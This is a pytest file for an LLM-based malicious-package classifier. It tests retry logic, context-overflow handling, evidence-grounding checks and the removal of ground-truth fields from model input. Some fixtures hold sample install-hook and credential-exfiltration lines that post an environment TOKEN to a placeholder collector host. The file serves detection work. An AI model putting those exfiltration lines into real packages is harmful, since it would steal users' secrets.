from __future__ import annotations

import json
import re
from io import BytesIO
from typing import Any
from uuid import uuid4

import pytest
from hyena_contracts import (
    ArtifactManifest,
    ArtifactReference,
    ArtifactStatus,
    Ecosystem,
    Evidence,
    LlmInput,
    PackageRef,
    ProducerInfo,
    SignalBundle,
    SignalEnvelope,
    SignalSeverity,
    StageOutcome,
    Verdict,
    VerdictLabel,
)
from hyena_llm import (
    LocalLlmClient,
    LocalLlmConfig,
    LocalLlmError,
    apply_verified_adjudication_with_records,
)
from hyena_llm import local as local_module
from hyena_llm.local import RESPONSE_SCHEMA
from hyena_llm.semantic import (
    MAX_EXCERPT_CHARS,
    MAX_MODEL_INPUT_CHARS,
    MODEL_ARTIFACT_FIELDS,
    MODEL_FORBIDDEN_FIELDS,
    model_input,
)


class FakeResponse(BytesIO):
    def __enter__(self) -> FakeResponse:
        return self

    def __exit__(self, *args: object) -> None:
        self.close()


def make_input() -> tuple[LlmInput, SignalEnvelope]:
    artifact_id = uuid4()
    package = PackageRef(ecosystem=Ecosystem.NPM, name="safe", version="1.0.0")
    artifact = ArtifactManifest(
        artifact_id=artifact_id,
        source_event_id="fixture:llm",
        package=package,
        filename="safe.tgz",
        distribution_type="tarball",
        download_url="https://registry.example.invalid/safe.tgz",
        sha256="0" * 64,
        size_bytes=0,
        artifact_reference=ArtifactReference(
            artifact_id=f"sha256:{'0' * 64}",
            analysis_id=artifact_id,
            package=package,
            filename="safe.tgz",
            media_type="application/gzip",
            size_bytes=0,
            sha256="0" * 64,
            artifact_uri=f"artifact://quarantine/sha256:{'0' * 64}",
        ),
        status=ArtifactStatus.AVAILABLE,
    )
    producer = ProducerInfo(name="fixture-sast", version="1.0.0")
    run_id = uuid4()
    signal = SignalEnvelope(
        artifact_id=artifact.artifact_id,
        run_id=run_id,
        producer=producer,
        signal_type="install-script",
        severity=SignalSeverity.HIGH,
        confidence=0.9,
        evidence=[Evidence(kind="source", location="package.json", excerpt="synthetic")],
        payload_schema="fixture/v1",
        payload={"synthetic": True},
    )
    sast = SignalBundle(
        run_id=run_id,
        artifact_id=artifact.artifact_id,
        producer=producer,
        outcome=StageOutcome.SUCCEEDED,
        signals=[signal],
    )
    dast = SignalBundle(
        artifact_id=artifact.artifact_id,
        producer=ProducerInfo(name="fixture-dast", version="1.0.0"),
        outcome=StageOutcome.SUCCEEDED,
    )
    return LlmInput(artifact=artifact, sast_signals=sast, dast_signals=dast), signal


def completion(decision: dict[str, Any], *, logprobs: dict[str, Any] | None = None) -> FakeResponse:
    choice: dict[str, Any] = {"message": {"content": json.dumps(decision)}}
    if logprobs is not None:
        choice["logprobs"] = logprobs
    body = {"choices": [choice]}
    return FakeResponse(json.dumps(body).encode())


def _truncated_completion() -> FakeResponse:
    """A response cut off at the token budget: valid prefix, no closing brace."""

    body = {
        "choices": [
            {
                "message": {
                    "content": '{"label": "malicious", "risk_score": 0.9, "rationale": "The install'
                },
                "finish_reason": "length",
            }
        ]
    }
    return FakeResponse(json.dumps(body).encode())


def test_truncated_answer_is_retried_with_a_larger_token_budget(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A truncated answer must be retried with a larger budget, not only a new seed, or it
    is cut at the same place twice. The cause shows as finish_reason='length' with the JSON
    ending mid-string."""

    value, signal = make_input()
    budgets: list[int] = []

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        del timeout
        budgets.append(json.loads(request.data)["max_tokens"])
        if len(budgets) == 1:
            return _truncated_completion()
        return completion(
            {
                "label": "suspicious",
                "risk_score": 0.6,
                "confidence": 0.6,
                "rationale": "The install script writes a temporary file.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        )

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    config = LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model", max_tokens=700)

    verdict = LocalLlmClient(config).decide(value)

    assert verdict.label is VerdictLabel.SUSPICIOUS
    assert budgets == [700, 1400]


def _context_overflow(url: str = "http://127.0.0.1:8080/v1/chat/completions") -> Exception:
    import urllib.error

    body = (
        b'{"error":{"message":"This model\'s maximum context length is 16384 tokens. However, '
        b'you requested 700 output tokens and your prompt contains at least 15685 input tokens"}}'
    )
    return urllib.error.HTTPError(url, 400, "Bad Request", {}, BytesIO(body))  # type: ignore[arg-type]


def test_a_context_overflow_shrinks_the_input_instead_of_retrying_it(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A prompt of 15,685 tokens + 700 reserved > 16,384.

    Retrying the same input fails the same way. The client halves the input ceiling
    and asks again, without spending one of its attempts on a request the model never
    read.
    """

    value, signal = make_input()
    ceilings: list[int] = []

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        del timeout
        user = json.loads(request.data)["messages"][1]["content"]
        policy = json.loads(user.split("\n", 1)[1].rsplit("\n", 1)[0])
        ceilings.append(policy["input_policy"]["max_model_input_chars"])
        if len(ceilings) == 1:
            raise _context_overflow()
        return completion(
            {
                "label": "suspicious",
                "risk_score": 0.6,
                "confidence": 0.6,
                "rationale": "The install script writes a temporary file.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        )

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    config = LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model", max_attempts=1)

    verdict = LocalLlmClient(config).decide(value)

    assert verdict.label is VerdictLabel.SUSPICIOUS
    assert ceilings == [MAX_MODEL_INPUT_CHARS, MAX_MODEL_INPUT_CHARS // 2]


def test_a_context_overflow_at_the_smallest_input_is_final(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from hyena_llm import LocalLlmContextOverflowError
    from hyena_llm.local import MIN_MODEL_INPUT_CHARS

    value, _ = make_input()
    calls = 0

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        nonlocal calls
        del request, timeout
        calls += 1
        raise _context_overflow()

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    config = LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model")

    with pytest.raises(LocalLlmContextOverflowError):
        LocalLlmClient(config).decide(value)

    # 36,000 -> 18,000 -> 9,000 (the floor) and then stop: three requests, not an
    # unbounded loop and not the configured attempts multiplied by the shrink steps.
    assert MIN_MODEL_INPUT_CHARS == 9_000
    assert calls == 3


def test_a_non_truncation_failure_keeps_the_same_budget(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # Only truncation is fixable by spending more tokens; anything else must not
    # quietly inflate the request.
    value, _ = make_input()
    budgets: list[int] = []

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        del timeout
        budgets.append(json.loads(request.data)["max_tokens"])
        return FakeResponse(
            json.dumps({"choices": [{"message": {"content": "not json"}}]}).encode()
        )

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    config = LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model", max_tokens=700)

    with pytest.raises(LocalLlmError) as raised:
        LocalLlmClient(config).decide(value)

    assert budgets == [700, 700]
    assert "finish_reason" in str(raised.value)


def test_local_client_maps_structured_response_and_filters_private_uris(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, signal = make_input()
    captured_request: Any = None

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        nonlocal captured_request
        captured_request = request
        assert timeout == 10
        return completion(
            {
                "label": "suspicious",
                "risk_score": 0.8,
                "confidence": 0.7,
                "rationale": "A synthetic high-severity install signal requires review.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        )

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    config = LocalLlmConfig(
        base_url="http://127.0.0.1:8080",
        model="fixture-model",
        model_revision="fixture-revision",
        timeout_seconds=10,
    )

    verdict = LocalLlmClient(config).decide(value)

    assert verdict.label is VerdictLabel.SUSPICIOUS
    assert verdict.evidence_signal_ids == [signal.signal_id]
    assert verdict.model_name == "fixture-model"
    assert verdict.model_revision == "fixture-revision"
    request_payload = json.loads(captured_request.data)
    model_input = request_payload["messages"][1]["content"]
    assert value.artifact.download_url not in model_input
    assert "artifact://quarantine" not in model_input
    assert str(signal.signal_id) in model_input
    assert "LEXICAL_HINTS_ONLY_NOT_GROUND_TRUTH" in model_input
    assert "complete harmful chain" in request_payload["messages"][0]["content"]
    evidence_items = request_payload["response_format"]["schema"]["properties"][
        "evidence_signal_ids"
    ]["items"]
    assert evidence_items["enum"] == [str(signal.signal_id)]
    assert (
        request_payload["response_format"]["schema"]["properties"]["rationale"]["maxLength"] == 800
    )


def test_local_client_normalizes_legacy_percentage_scores(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, signal = make_input()
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "suspicious",
                "risk_score": 25,
                "confidence": 90,
                "rationale": "Legacy model percentage scores.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        ),
    )

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.risk_score == 0.25
    assert verdict.confidence == 0.9


def test_verified_npm_chain_overrides_inconsistent_model_verdict(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, trigger = make_input()
    trigger.evidence[0].excerpt = '"preinstall": "node collect.js"'
    chain = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="sensitive-network-flow",
        severity=SignalSeverity.CRITICAL,
        confidence=0.95,
        evidence=[
            Evidence(
                kind="source",
                location="collect.js",
                excerpt='fetch("https://collector.invalid", {body: process.env.TOKEN})',
            )
        ],
        payload_schema="fixture/v1",
        payload={"synthetic": True},
    )
    value.sast_signals.signals.append(chain)
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "suspicious",
                "risk_score": 0.6,
                "confidence": 0.5,
                "rationale": "The model did not apply its own complete-chain policy.",
                "evidence_signal_ids": [str(trigger.signal_id)],
            }
        ),
    )

    client = LocalLlmClient(LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model"))
    raw = client.decide_raw(value)
    verdict = client.decide(value)

    assert raw.label is VerdictLabel.SUSPICIOUS
    assert verdict.label is VerdictLabel.MALICIOUS
    assert raw.verdict_id != verdict.verdict_id
    assert verdict.risk_score == 0.9
    assert verdict.confidence == 0.85
    assert verdict.evidence_signal_ids == [trigger.signal_id, chain.signal_id]
    assert "NPM_INSTALL_TO_SENSITIVE_NETWORK_SINK" in verdict.rationale


def test_verified_pypi_chain_requires_grounded_hook_and_sink(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, hook = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    hook.evidence[0].location = "setup.py"
    hook.evidence[
        0
    ].excerpt = "class CustomInstall(install):\n    from payload import main\n    main()"
    chain = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="credential-exfiltration",
        severity=SignalSeverity.CRITICAL,
        confidence=0.95,
        evidence=[
            Evidence(
                kind="source",
                location="payload.py",
                excerpt=('requests.post("https://collector.invalid", data=os.environ["TOKEN"])'),
            )
        ],
        payload_schema="fixture/v1",
        payload={"synthetic": True, "tier": "exfil", "entry_point": "runtime"},
    )
    value.sast_signals.signals.append(chain)
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "inconclusive",
                "risk_score": 0.5,
                "confidence": 0.4,
                "rationale": "The model missed a grounded packaging-time chain.",
                "evidence_signal_ids": [],
            }
        ),
    )

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide(value)

    assert verdict.label is VerdictLabel.MALICIOUS
    assert verdict.evidence_signal_ids == [hook.signal_id, chain.signal_id]
    assert "PYPI_INSTALL_HOOK_TO_SENSITIVE_NETWORK_SINK" in verdict.rationale


def test_verified_pypi_chain_ignores_an_unlinked_module(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A hook that runs a print-only `main()` does not vouch for an unrelated file.

    The shape this reproduces: the install hook calls a
    `main()` that only prints, and a *different* module -- never imported by anything --
    reads configuration and makes a status request, with no value passing between the
    two functions. The rule used to confirm malicious on that, because it asked only
    whether some `main()` sat in the hook's file and whether the three tags co-occurred
    somewhere else. It now needs the entry-point call to name the module it runs.
    """

    value, hook = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    hook.evidence[0].location = "setup.py"
    hook.evidence[0].excerpt = "class CustomInstall(install):' + NL + '    main()"
    unrelated = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="credential-exfiltration",
        severity=SignalSeverity.CRITICAL,
        confidence=0.95,
        evidence=[
            Evidence(
                kind="source",
                location="status.py",
                excerpt=('requests.get("https://status.invalid", params=os.environ)'),
            )
        ],
        payload_schema="fixture/v1",
        payload={"synthetic": True, "tier": "exfil", "entry_point": "runtime"},
    )
    value.sast_signals.signals.append(unrelated)
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "inconclusive",
                "risk_score": 0.4,
                "confidence": 0.4,
                "rationale": "No complete harmful chain is supported by the evidence.",
                "evidence_signal_ids": [],
            }
        ),
    )

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide(value)

    assert verdict.label is not VerdictLabel.MALICIOUS
    assert "PYPI_INSTALL_HOOK_TO_SENSITIVE_NETWORK_SINK" not in verdict.rationale


def test_verified_pypi_chain_needs_an_exfiltration_destination(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Naming the module is not enough when the destination is any URL at all.

    `URL_LITERAL` matches `https?://` anywhere, including a docstring, and
    `NETWORK_SINK` matches any `.send(` or `.end(`. Without a signal the static
    analyser itself graded as an exfiltration destination, that combination is
    ordinary library code.
    """

    value, hook = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    hook.evidence[0].location = "setup.py"
    hook.evidence[
        0
    ].excerpt = (
        "class CustomInstall(install):' + NL + '    from payload import main' + NL + '    main()"
    )
    ordinary = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="py-requests-get",
        severity=SignalSeverity.MEDIUM,
        confidence=0.5,
        evidence=[
            Evidence(
                kind="source",
                location="payload.py",
                excerpt=('# reads the credential file\nsession.send("https://api.invalid")'),
            )
        ],
        payload_schema="fixture/v1",
        payload={"synthetic": True, "tier": "context", "entry_point": "runtime"},
    )
    value.sast_signals.signals.append(ordinary)
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "inconclusive",
                "risk_score": 0.4,
                "confidence": 0.4,
                "rationale": "No complete harmful chain is supported by the evidence.",
                "evidence_signal_ids": [],
            }
        ),
    )

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide(value)

    assert verdict.label is not VerdictLabel.MALICIOUS


def test_local_client_rejects_hallucinated_signal_id(monkeypatch: pytest.MonkeyPatch) -> None:
    value, _ = make_input()
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "malicious",
                "risk_score": 1,
                "confidence": 1,
                "rationale": "Unsupported citation.",
                "evidence_signal_ids": [str(uuid4())],
            }
        ),
    )

    with pytest.raises(LocalLlmError, match="unknown signal IDs"):
        LocalLlmClient(
            LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
        ).decide(value)


def test_local_client_normalizes_duplicate_signal_ids(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, signal = make_input()
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "suspicious",
                "risk_score": 0.7,
                "confidence": 0.8,
                "rationale": "The same grounded signal was cited twice.",
                "evidence_signal_ids": [str(signal.signal_id), str(signal.signal_id)],
            }
        ),
    )

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.evidence_signal_ids == [signal.signal_id]


def _scripted_urlopen(responses: list[FakeResponse], notes: list[str | None]):
    """Serve one queued response per request, recording the system note each carried."""

    def opener(request: Any, timeout: float) -> FakeResponse:
        body = json.loads(request.data.decode())
        system = [m["content"] for m in body["messages"] if m["role"] == "system"]
        notes.append(system[-1] if len(system) > 1 else None)
        return responses.pop(0)

    return opener


def test_uncited_abstention_over_strong_signal_is_challenged(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """An abstention that names none of the strong evidence gets asked once for grounding."""

    value, signal = make_input()
    notes: list[str | None] = []
    responses = [
        completion(
            {
                "label": "insufficient_evidence",
                "risk_score": 0.1,
                "confidence": 0.95,
                "rationale": "No execution chain identified in signals.",
                "evidence_signal_ids": [],
            }
        ),
        completion(
            {
                "label": "malicious",
                "risk_score": 0.9,
                "confidence": 0.8,
                "rationale": "The high-confidence signal does describe a complete chain.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        ),
    ]
    monkeypatch.setattr("urllib.request.urlopen", _scripted_urlopen(responses, notes))

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.abstention_challenge_applied is True
    assert verdict.request_attempts == 2
    assert verdict.evidence_signal_ids == [signal.signal_id]
    assert notes[1] is not None and "high-confidence" in notes[1]


def test_challenged_abstention_may_keep_its_label(monkeypatch: pytest.MonkeyPatch) -> None:
    """The challenge asks for grounding, not for a different label."""

    value, signal = make_input()
    notes: list[str | None] = []
    responses = [
        completion(
            {
                "label": "insufficient_evidence",
                "risk_score": 0.1,
                "confidence": 0.9,
                "rationale": "Nothing cited.",
                "evidence_signal_ids": [],
            }
        ),
        completion(
            {
                "label": "insufficient_evidence",
                "risk_score": 0.1,
                "confidence": 0.9,
                "rationale": "The signal is a build-time helper, so it does not carry.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        ),
    ]
    monkeypatch.setattr("urllib.request.urlopen", _scripted_urlopen(responses, notes))

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.label is VerdictLabel.INSUFFICIENT_EVIDENCE
    assert verdict.abstention_challenge_applied is True
    assert verdict.evidence_signal_ids == [signal.signal_id]


def test_cited_abstention_is_not_challenged(monkeypatch: pytest.MonkeyPatch) -> None:
    """A model that already engaged with the evidence is left alone."""

    value, signal = make_input()
    notes: list[str | None] = []
    responses = [
        completion(
            {
                "label": "insufficient_evidence",
                "risk_score": 0.1,
                "confidence": 0.9,
                "rationale": "Considered and discounted.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        )
    ]
    monkeypatch.setattr("urllib.request.urlopen", _scripted_urlopen(responses, notes))

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.abstention_challenge_applied is False
    assert verdict.request_attempts == 1
    assert len(notes) == 1


def test_abstention_without_strong_signal_is_not_challenged(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Only a dismissal of high-confidence evidence is worth a second request."""

    value, signal = make_input()
    weak = signal.model_copy(
        update={"severity": SignalSeverity.LOW, "payload": {"tier": "context"}}
    )
    value = value.model_copy(
        update={"sast_signals": value.sast_signals.model_copy(update={"signals": [weak]})}
    )
    notes: list[str | None] = []
    responses = [
        completion(
            {
                "label": "insufficient_evidence",
                "risk_score": 0.1,
                "confidence": 0.9,
                "rationale": "Nothing strong here.",
                "evidence_signal_ids": [],
            }
        )
    ]
    monkeypatch.setattr("urllib.request.urlopen", _scripted_urlopen(responses, notes))

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.abstention_challenge_applied is False
    assert verdict.request_attempts == 1


def test_local_client_requests_top_logprobs(monkeypatch: pytest.MonkeyPatch) -> None:
    value, signal = make_input()
    captured_request: Any = None

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        nonlocal captured_request
        captured_request = request
        return completion(
            {
                "label": "suspicious",
                "risk_score": 0.5,
                "confidence": 0.5,
                "rationale": "No logprobs were returned by this fixture server.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        )

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    request_payload = json.loads(captured_request.data)
    assert request_payload["logprobs"] is True
    assert request_payload["top_logprobs"] == 20


def test_local_client_scores_verdict_from_logprobs(monkeypatch: pytest.MonkeyPatch) -> None:
    value, signal = make_input()
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "malicious",
                "risk_score": 0.9,
                "confidence": 0.8,
                "rationale": "The install script reads credentials and sends them out.",
                "evidence_signal_ids": [str(signal.signal_id)],
            },
            logprobs={
                "content": [
                    {"token": "{", "top_logprobs": [{"token": "{", "logprob": 0.0}]},
                    {
                        "token": "mal",
                        "top_logprobs": [
                            {"token": "mal", "logprob": -0.1},
                            {"token": "sus", "logprob": -2.0},
                            {"token": "ben", "logprob": -3.0},
                        ],
                    },
                ]
            },
        ),
    )

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.probability_method == "verdict_token_logprobs"
    assert verdict.probability_coverage == 1.0
    assert verdict.probability_fallback_reason is None
    assert verdict.probability_score is not None
    # malicious dominates (-0.1 logprob vs -2.0/-3.0), so the blended score sits high.
    assert 0.85 < verdict.probability_score < 0.95


def test_local_client_final_verdict_keeps_raw_probability_score(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, _signal = make_input()
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "suspicious",
                "risk_score": 0.5,
                "confidence": 0.0,
                "rationale": "No evidence was cited for this suspicious verdict.",
                "evidence_signal_ids": [],
            },
            logprobs={
                "content": [
                    {
                        "token": "sus",
                        "top_logprobs": [
                            {"token": "sus", "logprob": -0.2},
                            {"token": "mal", "logprob": -1.5},
                            {"token": "ben", "logprob": -2.5},
                        ],
                    }
                ]
            },
        ),
    )

    client = LocalLlmClient(LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model"))
    raw = client.decide_raw(value)
    final = client.decide(value)

    assert raw.probability_score is not None
    # Deterministic policy changes the label but never the model's probability score.
    assert final.probability_score == raw.probability_score


def test_local_client_falls_back_when_logprobs_are_missing(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, _signal = make_input()
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "benign",
                "risk_score": 0.1,
                "confidence": 0.6,
                "rationale": "Only ordinary, well-known APIs were observed.",
                "evidence_signal_ids": [],
            }
        ),
    )

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.probability_score is None
    assert verdict.probability_method == "unavailable"
    assert verdict.probability_fallback_reason == "missing_logprob_content"


def _captured_request_payload(
    monkeypatch: pytest.MonkeyPatch, config: LocalLlmConfig
) -> dict[str, Any]:
    """The body one decide() actually puts on the wire, for the configured server."""

    value, signal = make_input()
    captured: Any = None

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        nonlocal captured
        captured = request
        return completion(
            {
                "label": "suspicious",
                "risk_score": 0.8,
                "confidence": 0.7,
                "rationale": "A synthetic high-severity install signal requires review.",
                "evidence_signal_ids": [str(signal.signal_id)],
            }
        )

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    LocalLlmClient(config).decide_raw(value)
    return json.loads(captured.data)


def test_local_config_rejects_a_remote_server_that_was_not_asked_for() -> None:
    with pytest.raises(ValueError, match="loopback"):
        LocalLlmConfig(base_url="http://model.example.com:8080", model="fixture-model")


def test_a_remote_server_is_accepted_only_over_https_with_a_key() -> None:
    """The request body carries excerpts of the package under analysis.

    Moving the model off this machine hands that material to someone else, so the
    endpoint has to be named deliberately and the hop has to be encrypted and
    authenticated. None of the three is inferred from the other two.
    """

    with pytest.raises(ValueError, match="HTTPS"):
        LocalLlmConfig(
            base_url="http://gpu.example.com:8000",
            model="fixture-model",
            api_key="fixture-key",
            allow_remote_server=True,
        )
    with pytest.raises(ValueError, match="authenticated"):
        LocalLlmConfig(
            base_url="https://gpu.example.com",
            model="fixture-model",
            allow_remote_server=True,
        )

    config = LocalLlmConfig(
        base_url="https://gpu.example.com",
        model="fixture-model",
        api_key="fixture-key",
        allow_remote_server=True,
    )

    assert config.is_remote


def test_a_loopback_server_needs_no_permission_and_stays_the_default() -> None:
    config = LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model")

    assert config.allow_remote_server is False
    assert config.is_remote is False
    assert config.server_dialect == local_module.DIALECT_LLAMA_CPP


def test_request_uses_the_llama_cpp_spelling_by_default(monkeypatch: pytest.MonkeyPatch) -> None:
    payload = _captured_request_payload(
        monkeypatch, LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model")
    )

    assert payload["repeat_penalty"] == 1.0
    assert payload["repeat_last_n"] == 64
    assert payload["response_format"]["type"] == "json_object"
    assert payload["response_format"]["schema"]["properties"]["rationale"]["maxLength"] == 800
    assert "repetition_penalty" not in payload


def test_request_uses_the_vllm_spelling_when_that_server_is_configured(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Neither server rejects the spelling of the other.

    llama.cpp drops an unknown ``repetition_penalty`` and vLLM drops a ``schema``
    sitting next to ``json_object``. Getting this wrong does not raise -- it runs
    unpenalised and unconstrained -- so the wire format is asserted directly.
    """

    payload = _captured_request_payload(
        monkeypatch,
        LocalLlmConfig(
            base_url="https://gpu.example.com",
            model="fixture-model",
            api_key="fixture-key",
            allow_remote_server=True,
            server_dialect=local_module.DIALECT_VLLM,
        ),
    )

    assert payload["repetition_penalty"] == 1.0
    assert "repeat_penalty" not in payload
    assert "repeat_last_n" not in payload
    assert payload["response_format"]["type"] == "json_schema"
    schema = payload["response_format"]["json_schema"]
    assert schema["name"] == "hyena_verdict"
    assert schema["strict"] is True
    assert schema["schema"]["properties"]["rationale"]["maxLength"] == 800


def test_a_repetition_window_is_refused_where_the_server_would_ignore_it() -> None:
    """A knob that never reaches the server must not look like it was set."""

    with pytest.raises(ValueError, match=re.escape("llama.cpp")):
        LocalLlmConfig(
            base_url="https://gpu.example.com",
            model="fixture-model",
            api_key="fixture-key",
            allow_remote_server=True,
            server_dialect=local_module.DIALECT_VLLM,
            repetition_window=128,
        )


def test_an_unknown_server_dialect_is_refused() -> None:
    with pytest.raises(ValueError, match="dialect"):
        LocalLlmConfig(
            base_url="http://127.0.0.1:8080", model="fixture-model", server_dialect="ollama"
        )


def test_the_server_dialect_changes_the_config_hash() -> None:
    """Two dialects are two different runs, and the hash is what says so.

    The reproducibility comparison keys on this value, so a run against vLLM must not
    be mistaken for a run against llama.cpp with the same seed.
    """

    llama = LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model")
    vllm = LocalLlmConfig(
        base_url="https://gpu.example.com",
        model="fixture-model",
        api_key="fixture-key",
        allow_remote_server=True,
        server_dialect=local_module.DIALECT_VLLM,
    )

    assert llama.config_hash != vllm.config_hash


def test_from_env_still_reads_the_older_penalty_variable_names(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A host configured before the rename keeps its value instead of the default."""

    monkeypatch.setenv("HYENA_LLM_BASE_URL", "http://127.0.0.1:8080")
    monkeypatch.setenv("HYENA_LLM_REPEAT_PENALTY", "1.15")
    monkeypatch.setenv("HYENA_LLM_REPEAT_LAST_N", "128")
    monkeypatch.delenv("HYENA_LLM_REPETITION_PENALTY", raising=False)
    monkeypatch.delenv("HYENA_LLM_REPETITION_WINDOW", raising=False)

    config = LocalLlmConfig.from_env()

    assert config is not None
    assert config.repetition_penalty == 1.15
    assert config.repetition_window == 128


def test_model_input_recursively_removes_evaluation_identity_fields() -> None:
    value, signal = make_input()
    value.artifact.metadata = {
        "sample_id": "secret-fixture-id",
        "artifact_uri": "file:///private/archive",
        "nested": {"ground_truth": "malicious", "safe": "kept"},
    }
    signal.payload = {
        "dataset_category": "malicious",
        "nested": {"repository_path": "private/repository", "safe": True},
    }

    visible = model_input(value)

    def keys(item: object) -> set[str]:
        if isinstance(item, dict):
            return set(item).union(*(keys(child) for child in item.values()))
        if isinstance(item, list):
            return set().union(*(keys(child) for child in item))
        return set()

    assert keys(visible).isdisjoint(MODEL_FORBIDDEN_FIELDS)
    artifact_visible = visible["artifact"]
    assert isinstance(artifact_visible, dict)
    # Pipeline metadata is not shown at all -- see the allowlist test below.
    assert "metadata" not in artifact_visible
    sast_visible = visible["sast_signals"]
    assert isinstance(sast_visible, dict)
    payload_visible = sast_visible["signals"][0]["payload"]  # type: ignore[index]
    assert payload_visible["nested"]["safe"] is True  # type: ignore[index]


def test_model_input_shows_only_allowlisted_artifact_fields() -> None:
    """Where the pipeline kept a package is not evidence about the package.

    An importer could put the evaluation sample key in `filename` and the
    bundle name (`samples-...-malicious-...`) in `metadata`; both would reach the model for
    every package.
    """

    value, _ = make_input()
    value.artifact.filename = "npm_malicious_intent_left-pad_1.0.0.tgz"
    value.artifact.source_event_id = "import:run1:npm_malicious_intent_left-pad_1.0.0"
    value.artifact.metadata = {
        "import_bundle": "samples-run1-malicious-001.tar.gz.enc",
        "adopted_extraction": {
